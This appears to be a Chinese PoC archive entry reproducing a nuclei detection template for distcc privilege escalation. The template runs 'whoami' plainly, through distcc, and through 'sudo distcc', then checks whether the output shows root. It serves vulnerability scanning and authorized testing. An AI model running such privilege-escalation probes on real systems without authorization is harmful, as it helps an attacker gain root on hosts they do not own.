---
title: 'privesc-distcc: distcc - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: distcc
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-distcc.yaml
biupoc_url: https://poc.biu.life/ti/YfgCPAWsWr6ah4yU-E1S4xfHa_WOe9yLttcgsuRYp0sH_qXnPW6OaTupSKAMuozyOSEMd6J0td2ZZdzIZSj5
references:
- https://www.youtube.com/watch?v=DoUZFHwZntY
- https://medium.com/@cyb3rleo/breaching-the-compilers-fortress-a-distcc-daemon-infiltration-chronicle-caa55db30607
- https://samsclass.info/124/proj14/p18xLPE.htm
- https://www.computersecuritystudent.com/SECURITY_TOOLS/METASPLOITABLE/EXPLOIT/lesson2/index.html
- https://hacktricks.wiki/en/network-services-pentesting/3632-pentesting-distcc.html
- https://blcklstdbb.gitbooks.io/hackmd/chapter1.html
- https://www.scribd.com/document/585889943/Horizontal-Privilege-E-Report-PDF
- https://notes.anggipradana.com/tutorial/linux-privilege-escalation/linux-privilege-escalation-with-msf
- https://mygit.osfipin.com/release/139076779
- https://www.exploit-db.com/exploits/9915
- https://www.exploit-db.com/exploits/8572
---

# privesc-distcc: distcc - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YfgCPAWsWr6ah4yU-E1S4xfHa_WOe9yLttcgsuRYp0sH_qXnPW6OaTupSKAMuozyOSEMd6J0td2ZZdzIZSj5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：distcc
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

distcc is a distributed compilation tool for C, C++, and Objective-C. It allows a user to distribute compilation of these languages across several machines on a network, which can significantly speed up the compilation process for large projects.

## PoC

```yaml
id: privesc-distcc

info:
  name: distcc - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    distcc is a distributed compilation tool for C, C++, and Objective-C. It allows a user to distribute compilation of these languages across several machines on a network, which can significantly speed up the compilation process for large projects.
  reference:
    - https://gtfobins.github.io/gtfobins/distcc/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,distcc,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      distcc whoami

  - engine:
      - sh
      - bash
    source: |
      sudo distcc whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022004f0afdc5b3c9342ef019e876690b300199e5c87468b6413ba0064f5ca48ac3a022100cc404e6e81d1d96c0ea0c88e4121731b7f5a1f57bcf2c5820c1855e12c3867d9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-distcc-distcc-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-distcc-distcc-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-distcc.yaml
- https://www.youtube.com/watch?v=DoUZFHwZntY
- https://medium.com/@cyb3rleo/breaching-the-compilers-fortress-a-distcc-daemon-infiltration-chronicle-caa55db30607
- https://samsclass.info/124/proj14/p18xLPE.htm
- https://www.computersecuritystudent.com/SECURITY_TOOLS/METASPLOITABLE/EXPLOIT/lesson2/index.html
- https://hacktricks.wiki/en/network-services-pentesting/3632-pentesting-distcc.html
- https://blcklstdbb.gitbooks.io/hackmd/chapter1.html
- https://www.scribd.com/document/585889943/Horizontal-Privilege-E-Report-PDF
- https://notes.anggipradana.com/tutorial/linux-privilege-escalation/linux-privilege-escalation-with-msf
- https://mygit.osfipin.com/release/139076779
- https://www.exploit-db.com/exploits/9915
- https://www.exploit-db.com/exploits/8572
